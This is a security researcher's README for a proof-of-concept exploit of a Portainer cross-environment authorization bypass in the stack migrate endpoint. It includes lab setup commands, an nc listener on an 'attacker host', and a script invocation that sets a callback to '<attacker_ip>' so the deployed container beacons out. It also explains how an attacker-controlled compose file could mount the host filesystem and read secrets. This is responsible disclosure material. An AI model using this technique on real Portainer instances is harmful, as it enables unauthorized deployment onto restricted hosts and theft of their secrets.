# GHSA-26rq-47jh-jrgv

Proof of concept for a cross-environment authorization bypass in Portainer stack migration.

**Advisory:** [GHSA-26rq-47jh-jrgv](https://github.com/portainer/portainer/security/advisories/GHSA-26rq-47jh-jrgv)  
**Research Write-up:** [Portainer Cross-Environment Authz Bypass](https://avdibasic.github.io/p/portainer-cross-environment-authz-bypass)  
**Severity:** Moderate (CVSS 6.4, `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:N/VI:N/VA:N/SC:H/SI:H/SA:N`)  
**CWE:** CWE-862 Missing Authorization, CWE-863 Incorrect Authorization, CWE-639 Authorization Bypass Through User-Controlled Key  
**Affected:** `>= 2.45.0, < 2.45.5`, `>= 2.21.4, < 2.45.0`, `>= 3.0.0, < 3.2.0`  
**Fixed in:** 2.45.5 (LTS) and 3.2.0 (Business Edition)  
**Reported by:** [avdibasic](https://github.com/avdibasic)

![Portainer cross-environment stack migration attack overview](portainer-attack-overview.svg)

## The finding

Portainer lets a user migrate an existing stack from one environment to another. The migrate handler (`POST /api/stacks/{id}/migrate`) authorizes the caller against the stack's current (source) environment, where the stack already lives, but never against the target environment named in the request body.

The target is read from the `EndpointID` field of the request. Any authenticated user with stack-management rights on one environment can therefore deploy a stack onto any environment in the instance, including environments they have no access to. Because the deployed compose file is attacker controlled, the workload that lands on the target can bind-mount the host filesystem, reach internal-only networks, and read secrets on an environment the user was never granted. The migrated stack is also removed from its source.

In short, a user confined to a development environment can deploy workloads into production or onto a restricted host. For a full walkthrough and code analysis, see the [research blog post](https://avdibasic.github.io/p/portainer-cross-environment-authz-bypass).

## What the PoC does

`poc.sh` demonstrates the bypass end to end without a weaponized payload:

1. Authenticates as a low-privilege user (`lowpriv`).
2. As that user, creates a stack on a source environment the user is authorized for.
3. As that user, calls the migrate endpoint with the `EndpointID` of a target environment the user is **not** authorized for.
4. Confirms the migration returned `200` and that the stack landed on the unauthorized target.

The migrated stack is a single `alpine` container that prints its hostname and user and makes one outbound `wget` request to a callback address you control. That is a harmless beacon used only to prove that the workload actually executed on the target. There is no reverse shell and no destructive action.

## Why admin credentials appear in the script

The exploit runs entirely as `lowpriv`. The admin token is used only to produce independent evidence a reader can trust: listing the users and environments before the run, and confirming through the Docker API proxy that the migrated container is really running on the target environment. The admin account is not part of the vulnerability and is not needed to trigger it.

## Lab setup

Start a vulnerable Portainer CE and an agent, both on 2.45.4:

```bash
docker volume create portainer_data
docker run -d -p 9443:9443 -p 9000:9000 --name portainer \
  -v /var/run/docker.sock:/var/run/docker.sock \
  -v portainer_data:/data \
  portainer/portainer-ce:2.45.4

docker run -d -p 9001:9001 --name portainer_agent \
  -v /var/run/docker.sock:/var/run/docker.sock \
  -v /var/lib/docker/volumes:/var/lib/docker/volumes \
  portainer/agent:2.45.4
```

Then:

1. Log in as administrator and complete the initial setup.
2. Create a standard user `lowpriv`.
3. Add the agent as a new environment (Environments, Add environment, Docker Standalone, Agent). Point it at the bridge gateway shown by `docker network inspect bridge --format '{{(index .IPAM.Config 0).Gateway}}'` on port `9001`.
4. Under the agent environment, Manage access, add `lowpriv`.
5. Note the endpoint IDs of the agent environment (source, authorized for `lowpriv`) and the `local` environment (target, not authorized for `lowpriv`).

## Usage

Start a listener for the callback on your attacker host, or let the script start a short-lived one:

```bash
nc -lnvp 4444
```

Run the PoC with the variables set for your lab:

```bash
PORTAINER_URL="[https://127.0.0.1:9443](https://127.0.0.1:9443)" \
ADMIN_USER="admin" ADMIN_PASS='Admin123456!' \
LOWPRIV_USER="lowpriv" LOWPRIV_PASS='Lowpriv123456!' \
SOURCE_ENDPOINT_ID=<agent_endpoint_id> \
TARGET_ENDPOINT_ID=<target_endpoint_id> \
CALLBACK_HOST="<attacker_ip>" CALLBACK_PORT=4444 \
CALLBACK_LISTEN=true CLEANUP=false \
./poc.sh
```

## Variables

| Variable | Purpose | Default |
| --- | --- | --- |
| `PORTAINER_URL` | Base URL of the Portainer instance | `https://127.0.0.1:9443` |
| `ADMIN_USER` / `ADMIN_PASS` | Admin login, evidence only | `admin` / `Admin123456!` |
| `LOWPRIV_USER` / `LOWPRIV_PASS` | The attacking low-privilege user | `lowpriv` / `Lowpriv123456!` |
| `SOURCE_ENDPOINT_ID` | Environment `lowpriv` is authorized for | `4` |
| `TARGET_ENDPOINT_ID` | Environment `lowpriv` is **not** authorized for | `3` |
| `CALLBACK_HOST` / `CALLBACK_PORT` | Where the migrated container beacons to | `192.168.182.1` / `4444` |
| `CALLBACK_LISTEN` | Auto-start a short-lived `nc` listener | `true` |
| `CLEANUP` | Delete the test stack when done | `false` |

## Expected result

A `200` on the migrate call, the stack record written to the unauthorized target, a matching running container seen through the Docker API proxy on that target, and one inbound callback captured by the listener. Together these confirm the cross-environment authorization bypass.

## Responsible use

This proof of concept is for authorized testing on systems you own or have permission to assess. It is deliberately non-destructive. Use it to validate exposure and to confirm the fix in 2.45.5 or 3.2.0, where the migrate handler authorizes the target environment before deploying. Additional context and analysis are available in the [research blog post](https://avdibasic.github.io/p/portainer-cross-environment-authz-bypass).
